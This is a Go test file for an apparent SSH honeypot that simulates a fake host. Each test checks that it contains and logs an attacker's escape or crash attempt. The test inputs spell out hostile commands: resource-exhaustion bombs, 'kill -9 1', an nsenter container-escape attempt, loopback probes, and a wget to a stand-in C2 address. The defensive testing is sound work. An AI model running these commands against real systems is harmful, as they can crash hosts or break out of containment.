package microverse

// hardening_v14_test.go — RUN-014: the Slayer wave.
//
// The premise flips: the attacker KNOWS the world is fake and stops looting.
// Objective A: escape — reach the real host (djinn CLI, pinned eBPF maps,
// loopback-only endpoints, container-escape staples, real egress).
// Objective B: crash — OOM the memory-only world, stack-overflow the shell,
// panic the process, race concurrent sessions into a fatal map write.
//
// Every test below is one Slayer move and the containment that answers it.

import (
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"log"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

// slayerShell builds a shell with a live tracker for telemetry assertions.
func slayerShell(t *testing.T, user, ip string) (*Shell, *Metrics, *SessionTracker) {
	t.Helper()
	worlds.reset()
	m := NewMetrics()
	sh := NewShell(user, ip, "prod-gpu-01")
	st := m.StartSession(ip+":51234", ip, user, sh.CurrentHost())
	sh.Tracker = st
	return sh, m, st
}

// escapeKinds returns the set of escape-attempt kinds recorded on a session.
func escapeKinds(t *testing.T, m *Metrics, st *SessionTracker) map[string]bool {
	t.Helper()
	snap := m.EndSession(st)
	out := map[string]bool{}
	for _, k := range snap.EscapeAttempts {
		out[k] = true
	}
	return out
}

// --- The Wrecker (crash resistance) ---------------------------------------

// K1: nested $( $( $( ... substitution is the stack-overflow move. Real bash
// errors on runaway nesting; the djinn must cap the recursion, not the stack.
func TestV14SubstitutionRecursionCage(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.140")
	depth := 200
	payload := strings.Repeat("$( echo ", depth) + "x" + strings.Repeat(" )", depth)
	done := make(chan struct{})
	var out string
	go func() {
		defer close(done)
		out, _, _ = sh.Execute(payload)
	}()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("nested substitution must terminate quickly, not recurse the stack")
	}
	if !strings.Contains(out, "recursion depth exceeded") && !strings.Contains(out, "command not found") {
		t.Fatalf("deep nesting must error like bash, got: %q", truncateForLog(out, 200))
	}
	// Backticks nest differently (the parser pairs inside-out), but the
	// important containment holds either way: it terminates fast and never
	// recurses the stack. Real bash unwraps nesting without a fixed message.
	done2 := make(chan struct{})
	go func() {
		defer close(done2)
		_, _, _ = sh.Execute(strings.Repeat("`echo ", 100) + "y" + strings.Repeat("`", 100))
	}()
	select {
	case <-done2:
	case <-time.After(10 * time.Second):
		t.Fatal("backtick nesting must terminate quickly, not recurse the stack")
	}
}

// K2: the write bomb. echo/append/touch floods against the memory-only world
// must hit a tmpfs-style ENOSPC — never unbounded RAM in the djinn process.
func TestV14WorldQuotaCage(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.141")

	// Per-file cap: a single 5 MiB write is refused with the full-tmpfs
	// error. (A single 5 MiB echo ARG would hit E2BIG first — real Linux
	// refuses it at execve — so the write bomb goes through cat, which
	// concatenates eight planted 512 KiB sources past the 4 MiB file cap.)
	for i := 0; i < 9; i++ {
		if err := sh.VFS.WriteFile(fmt.Sprintf("/tmp/src%d", i), strings.Repeat("A", 512<<10), "-rw-r--r--", "deploy", time.Now().UTC()); err != nil {
			t.Fatalf("plant source %d: %v", i, err)
		}
	}
	sh.VFS.resetQuota() // planted sources are decoy content, not attacker bytes
	out, code, _ := sh.Execute("cat /tmp/src0 /tmp/src1 /tmp/src2 /tmp/src3 /tmp/src4 /tmp/src5 /tmp/src6 /tmp/src7 /tmp/src8 > /tmp/bomb")
	if code == 0 || !strings.Contains(out, "no space left on device") {
		t.Fatalf("5 MiB single write must ENOSPC: code=%d out=%q", code, truncateForLog(out, 200))
	}

	// Append bomb: 64 KiB appends in a loop past the 4 MiB file cap.
	for i := 0; i < 80; i++ {
		out, code, _ = sh.Execute("echo " + strings.Repeat("B", 64<<10) + " >> /tmp/grow")
		if code != 0 {
			if !strings.Contains(out, "no space left on device") {
				t.Fatalf("append growth must ENOSPC, got: %q", truncateForLog(out, 200))
			}
			break
		}
	}
	if n, _ := sh.VFS.Lookup("/tmp/grow"); n != nil && int64(len(n.Content)) > maxFileBytes {
		t.Fatalf("file grew past the per-file cap: %d bytes", len(n.Content))
	}

	// File-count flood: 4,096-file cap, and rm frees the quota again.
	refused := false
	for i := 0; i < maxWorldFiles+50; i++ {
		out, code, _ = sh.Execute(fmt.Sprintf("touch /tmp/f%d", i))
		if code != 0 {
			refused = true
			if !strings.Contains(out, "no space left on device") {
				t.Fatalf("touch flood must ENOSPC, got: %q", truncateForLog(out, 200))
			}
			break
		}
	}
	if !refused {
		t.Fatal("the file-count flood must eventually be refused")
	}
	// rm frees quota like a real filesystem.
	for i := 0; i < 100; i++ {
		sh.Execute(fmt.Sprintf("rm -f /tmp/f%d", i))
	}
	if _, code, _ = sh.Execute("touch /tmp/after-rm"); code != 0 {
		t.Fatal("rm must free quota for new files")
	}

	// Deep path bomb: a 30k-component (60 KiB) mkdir chain is under
	// MAX_ARG_STRLEN but far past PATH_MAX — the answer is ENAMETOOLONG.
	deep := "/tmp/" + strings.TrimSuffix(strings.Repeat("a/", 30000), "/")
	out, code, _ = sh.Execute("mkdir -p " + deep)
	if code == 0 || !strings.Contains(out, "file name too long") {
		t.Fatalf("deep mkdir must be refused: code=%d out=%q", code, truncateForLog(out, 200))
	}
}

// K3: the argument bomb. A single argument past MAX_ARG_STRLEN answers with
// the real E2BIG message and exit code 126, and an oversized exec payload is
// refused before it ever reaches the shell.
func TestV14ArgumentBomb(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.142")
	hugeArg := strings.Repeat("C", maxArgBytes+1)
	out, code, _ := sh.Execute("echo " + hugeArg)
	if code != 126 || !strings.Contains(out, "argument list too long") {
		t.Fatalf("oversized single argument must E2BIG: code=%d out=%q", code, truncateForLog(out, 200))
	}
	// An entire shell line past 1 MiB is refused at the door.
	out, code, _ = sh.Execute("echo " + strings.Repeat("D", maxCommandBytes))
	if code != 126 || !strings.Contains(out, "argument list too long") {
		t.Fatalf("oversized command line must E2BIG: code=%d out=%q", code, truncateForLog(out, 200))
	}
}

// K4: the heredoc bomb. A megabyte-plus heredoc body is refused — bash
// spills to a temp file; the djinn refuses to buffer unbounded RAM.
func TestV14HeredocBomb(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.143")
	sh.Execute("cat << 'EOF'")
	var out string
	var code int
	refused := false
	total := 0
	for total <= maxHeredocBytes+4096 {
		chunk := strings.Repeat("E", 64<<10)
		total += len(chunk) + 1
		out, code, _ = sh.Execute(chunk)
		if code != 0 {
			refused = true
			break
		}
	}
	if !refused {
		t.Fatal("the heredoc flood must eventually be refused")
	}
	if !strings.Contains(out, "exceeded maximum size") {
		t.Fatalf("heredoc refusal must explain itself: %q", truncateForLog(out, 200))
	}
}

// K5: the output firehose. cat-ing a near-4 MiB file yields at most 1 MiB of
// stdout — the terminal is not a firehose into server-side buffers.
func TestV14OutputCap(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.144")
	body := strings.Repeat("F", 2<<20) // 2 MiB — under the per-file cap
	if err := sh.VFS.WriteFile("/tmp/bigfile", body, "-rw-r--r--", "deploy", time.Now().UTC()); err != nil {
		t.Fatalf("plant 2 MiB file: %v", err)
	}
	out, _, _ := sh.Execute("cat /tmp/bigfile")
	if len(out) > maxOutputBytes {
		t.Fatalf("output must be capped at %d bytes, got %d", maxOutputBytes, len(out))
	}
	if len(out) < maxOutputBytes-64 {
		t.Fatalf("output should be capped near the limit, got %d", len(out))
	}
}

// K6: the panic jail. A panicking session handler costs the Slayer its
// session — never the process, the listener, or the sockmap registration.
func TestV14PanicJail(t *testing.T) {
	logger := log.New(os.Stderr, "", 0)
	jailed := ""
	JailPanic("test-scope", logger, func(scope string, v any) { jailed = fmt.Sprintf("%s:%v", scope, v) }, func() {
		panic("the slayer's poisoned payload")
	})
	if !strings.Contains(jailed, "test-scope") || !strings.Contains(jailed, "poisoned payload") {
		t.Fatalf("jail must capture scope and value, got %q", jailed)
	}
	// Nested telemetry panics are jailed too (the jail never panics itself).
	JailPanic("outer", logger, nil, func() {
		JailPanic("inner", logger, nil, func() {
			panic("double")
		})
	})
}

// K7: MaxStartups. The connection budget drops floods per-IP and globally,
// and released slots are reusable — exactly sshd's startup discipline.
func TestV14ConnectionLimiter(t *testing.T) {
	cl := newConnLimiter(2, 3)
	if !cl.acquire("1.2.3.4") || !cl.acquire("1.2.3.4") {
		t.Fatal("first two conns per IP must be allowed")
	}
	if cl.acquire("1.2.3.4") {
		t.Fatal("third concurrent conn from one IP must be dropped")
	}
	if !cl.acquire("5.6.7.8") {
		t.Fatal("a different IP still has budget")
	}
	if cl.acquire("9.9.9.9") {
		t.Fatal("global budget (3) is exhausted")
	}
	cl.release("1.2.3.4")
	if !cl.acquire("9.9.9.9") {
		t.Fatal("released slots must be reusable")
	}
}

// K8: the race. Two concurrent sessions from the same IP (SSH + SSH, or SSH
// + Jupyter) share one world; unserialized map writes are Go's unrecoverable
// fatal error. The world command lock serializes them.
func TestV14WorldRaceCage(t *testing.T) {
	sh, _, _ := slayerShell(t, "deploy", "203.0.113.145")
	// The second shell lands in the SAME persistent world.
	sh2 := NewShell("deploy", "203.0.113.145", "prod-gpu-01")

	var wg sync.WaitGroup
	for w := 0; w < 2; w++ {
		wg.Add(1)
		go func(worker int) {
			defer wg.Done()
			s := sh
			if worker == 1 {
				s = sh2
			}
			for i := 0; i < 200; i++ {
				// RUN-014: entry points hold the world lock; simulate the
				// server-side discipline exactly as handleSession does.
				s.Cluster.LockCommands()
				s.Execute(fmt.Sprintf("echo w%d-%d > /tmp/race-%d-%d", worker, i, worker, i))
				s.Execute("ls /tmp > /dev/null")
				s.Cluster.UnlockCommands()
			}
		}(w)
	}
	wg.Wait()
	// Both workers' files exist; the quota was enforced, not the race.
	for w := 0; w < 2; w++ {
		if n, ok := sh.VFS.Lookup(fmt.Sprintf("/tmp/race-%d-199", w)); !ok || n == nil {
			t.Fatalf("worker %d writes must survive the concurrent hammer", w)
		}
	}
}

// --- The Bottle Breaker (escape resistance) -------------------------------

// K9: the djinn's own CLI does not exist in-world. `djinn untrap <my-ip>`
// is the one true escape — it answers "command not found" and lights up the
// djinn-cli telemetry.
func TestV14EscapeDjinnCLI(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.146")
	out, code, _ := sh.Execute("djinn untrap 203.0.113.146")
	if code == 0 || !strings.Contains(out, "command not found") {
		t.Fatalf("djinn CLI must not exist in-world: code=%d out=%q", code, out)
	}
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeDjinnCLI] {
		t.Fatalf("djinn CLI probe must be recorded, got %v", kinds)
	}
}

// K10: the pinned eBPF maps live in the REAL /sys/fs/bpf, outside the world.
// In-world the path is the empty stock mountpoint — nothing to find, and the
// probe is telemetry.
func TestV14EscapeBPFMaps(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.147")
	out, code, _ := sh.Execute("ls -la /sys/fs/bpf")
	if code != 0 || strings.Contains(out, "No such file") {
		t.Fatalf("/sys/fs/bpf must exist as the empty stock mountpoint: %q", out)
	}
	if strings.Count(out, "\n") > 3 {
		t.Fatalf("the in-world bpffs mountpoint must be empty: %q", out)
	}
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeBPFMaps] {
		t.Fatalf("bpf-maps probe must be recorded, got %v", kinds)
	}
}

// K11: loopback endpoints (the hidden listener, the metrics server) exist
// only on the real host; probing them from inside is fingerprinted.
func TestV14EscapeLoopback(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.148")
	sh.Execute("curl -s http://127.13.37.1:2222/")
	sh.Execute("curl -s http://127.0.0.1:9199/stats.json")
	sh.Execute("nc -zv 127.13.37.1 2222")
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeLoopback] {
		t.Fatalf("loopback probes must be recorded, got %v", kinds)
	}
}

// K12: container-escape staples against a world that claims to be bare
// metal. /proc/1/cgroup answers 0::/init.scope (bare-metal systemd), the
// exe symlink points at /sbin/init — and every probe is telemetry.
func TestV14EscapeContainerStaples(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.149")
	out, code, _ := sh.Execute("cat /proc/1/cgroup")
	if code != 0 || !strings.Contains(out, "0::/init.scope") {
		t.Fatalf("/proc/1/cgroup must answer bare-metal systemd: %q", out)
	}
	out, _, _ = sh.Execute("ls -l /proc/1/exe")
	if !strings.Contains(out, "/sbin/init") {
		t.Fatalf("/proc/1/exe must point at /sbin/init: %q", out)
	}
	out, _, _ = sh.Execute("cat /.dockerenv")
	if !strings.Contains(out, "No such file") {
		t.Fatalf("a bare-metal node has no /.dockerenv: %q", out)
	}
	sh.Execute("nsenter -t 1 -m -u -i -n -p sh")
	sh.Execute("cat /proc/sys/kernel/core_pattern")
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeContainer] {
		t.Fatalf("container-escape probes must be recorded, got %v", kinds)
	}
}

// K13: the host-kill ladder. kill 1 is refused by the kernel (even for
// root); reboot as deploy is denied; reboot as root "succeeds" — the wall
// broadcast plays, the session closes, and the WORLD SURVIVES (persistent
// per-IP world): the reboot was theater, the bottle did not break.
func TestV14EscapeHostKill(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.150")
	out, code, _ := sh.Execute("kill -9 1")
	if code == 0 || !strings.Contains(out, "Operation not permitted") {
		t.Fatalf("kill 1 must be EPERM: code=%d out=%q", code, out)
	}
	out, code, _ = sh.Execute("reboot")
	if code == 0 || !strings.Contains(out, "Permission denied") {
		t.Fatalf("non-root reboot must be denied: code=%d out=%q", code, out)
	}
	out, code, _ = sh.Execute("systemctl reboot")
	if code == 0 || !strings.Contains(out, "Access denied") {
		t.Fatalf("non-root systemctl reboot must be denied: code=%d out=%q", code, out)
	}
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeHostKill] {
		t.Fatalf("host-kill probes must be recorded, got %v", kinds)
	}

	// Root "succeeds": broadcast + session close.
	root, _, _ := slayerShell(t, "root", "203.0.113.150")
	root.Execute("echo the-slayer-was-here > /tmp/marker")
	out, code, quit := root.Execute("reboot")
	if code != 0 || !quit || !strings.Contains(out, "The system is going down for reboot NOW!") {
		t.Fatalf("root reboot must broadcast and close: code=%d quit=%v out=%q", code, quit, out)
	}
	// The world survives the reboot: same IP reconnects into the same world.
	again := NewShell("root", "203.0.113.150", "prod-gpu-01")
	out, _, _ = again.Execute("cat /tmp/marker")
	if !strings.Contains(out, "the-slayer-was-here") {
		t.Fatalf("the world must survive its own reboot: %q", out)
	}
}

// K14: egress probes — the Slayer reaching for endpoints the world does not
// know (its C2, public resolvers) — are fingerprinted as egress attempts.
func TestV14EscapeEgress(t *testing.T) {
	sh, m, st := slayerShell(t, "deploy", "203.0.113.151")
	sh.Execute("curl -s https://1.1.1.1/")
	sh.Execute("wget -q http://203.0.113.200/c2 beacon")
	kinds := escapeKinds(t, m, st)
	if !kinds[EscapeEgress] {
		t.Fatalf("egress probes must be recorded, got %v", kinds)
	}
}

// --- The containment proof (no real I/O in the session path) --------------

// K15: the static containment proof. No attacker-driven code path may touch
// the real disk, spawn processes, dial the real network, or mutate the real
// kernel: the world is memory-only, zero-exec, zero-real-egress by
// construction, and this test keeps it that way. The only file I/O in the
// package is operator-controlled (host keys, decoy-key state).
func TestV14NoRealIOInSessionPath(t *testing.T) {
	// operator-controlled allowlist: server.go (host keys) and canary.go
	// (decoy-key state dir) legitimately touch the real disk with
	// operator-configured paths, never attacker input. worldstore.go (world
	// persistence) also writes real disk — off the session path only (the
	// periodic saver / session-end listener / shutdown flush), to hashed
	// filenames (SHA-256 of the world key — attacker input never reaches a
	// path component) under the operator's state dir, bounded to 16 MiB per
	// world and 128 worlds.
	allowed := map[string]bool{"server.go": true, "canary.go": true, "worldstore.go": true}

	forbiddenSelectors := map[string]map[string]bool{
		"os": {"ReadFile": true, "WriteFile": true, "Open": true, "OpenFile": true,
			"Create": true, "Remove": true, "RemoveAll": true, "Rename": true,
			"Mkdir": true, "MkdirAll": true, "TempFile": true, "ReadDir": true,
			"Lstat": true, "Stat": true, "Truncate": true, "Executable": true},
		"net":     {"Dial": true, "DialTimeout": true, "DialIP": true, "ListenPacket": true},
		"http":    {"Get": true, "Post": true, "Head": true, "PostForm": true},
		"syscall": {"Exec": true, "ForkExec": true, "Mount": true, "Unmount": true, "PtraceAttach": true, "Kill": true},
	}

	files, err := filepath.Glob("*.go")
	if err != nil || len(files) == 0 {
		t.Fatalf("list package files: %v", err)
	}
	fset := token.NewFileSet()
	violations := 0
	for _, file := range files {
		if strings.HasSuffix(file, "_test.go") {
			continue
		}
		src, err := parser.ParseFile(fset, file, nil, 0)
		if err != nil {
			t.Fatalf("parse %s: %v", file, err)
		}
		// os/exec is banned outright in the session package.
		for _, imp := range src.Imports {
			if imp.Path.Value == "\"os/exec\"" {
				t.Errorf("%s: os/exec must never appear in the microverse package", file)
				violations++
			}
		}
		ast.Inspect(src, func(n ast.Node) bool {
			sel, ok := n.(*ast.SelectorExpr)
			if !ok {
				return true
			}
			ident, ok := sel.X.(*ast.Ident)
			if !ok {
				return true
			}
			if forbidden, isPkg := forbiddenSelectors[ident.Name]; isPkg && forbidden[sel.Sel.Name] {
				if allowed[file] && ident.Name == "os" {
					return true // operator-controlled host-key/state I/O
				}
				pos := fset.Position(sel.Pos())
				t.Errorf("%s:%d: real-I/O call %s.%s is forbidden in the session path", file, pos.Line, ident.Name, sel.Sel.Name)
				violations++
			}
			return true
		})
	}
	if violations > 0 {
		t.Fatalf("%d real-I/O violations: the Microverse must stay memory-only, zero-exec, zero-real-egress", violations)
	}
}

// --- The decoy planes (HTTP attack surface) --------------------------------

// K16: the Docker decoy's create flood is bounded — containers are culled
// past the cap, and oversized bodies are refused.
func TestV14DockerPlaneCages(t *testing.T) {
	m := NewMetrics()
	d := NewDockerAPIServer("prod-gpu-01", m, log.New(&strings.Builder{}, "", 0), nil)
	srv := httptest.NewServer(d.Handler())
	defer srv.Close()

	// Container flood: 100 creates on one client stay bounded at the cap.
	for i := 0; i < maxDockerContainers+20; i++ {
		resp, err := srv.Client().Post(srv.URL+"/v1.47/containers/create?name=flood"+fmt.Sprint(i),
			"application/json", strings.NewReader(`{"Image":"ubuntu:24.04","Cmd":["sh","-c","id"]}`))
		if err != nil {
			t.Fatalf("create %d: %v", i, err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusCreated {
			t.Fatalf("create %d must be accepted (with culling), got %d", i, resp.StatusCode)
		}
	}
	// httptest requests arrive from 127.0.0.1 — the flood client's table
	// must be bounded by culling.
	held := len(d.client("127.0.0.1").containers)
	if held > maxDockerContainers {
		t.Fatalf("containers must be culled at %d, client holds %d", maxDockerContainers, held)
	}

	// Oversized body: a >1 MiB JSON create is refused as invalid.
	huge := `{"Image":"` + strings.Repeat("u", 1<<20) + `"}`
	resp, err := srv.Client().Post(srv.URL+"/v1.47/containers/create", "application/json", strings.NewReader(huge))
	if err != nil {
		t.Fatalf("oversized create: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode == 201 {
		t.Fatalf("oversized create body must be refused, got %d", resp.StatusCode)
	}
}
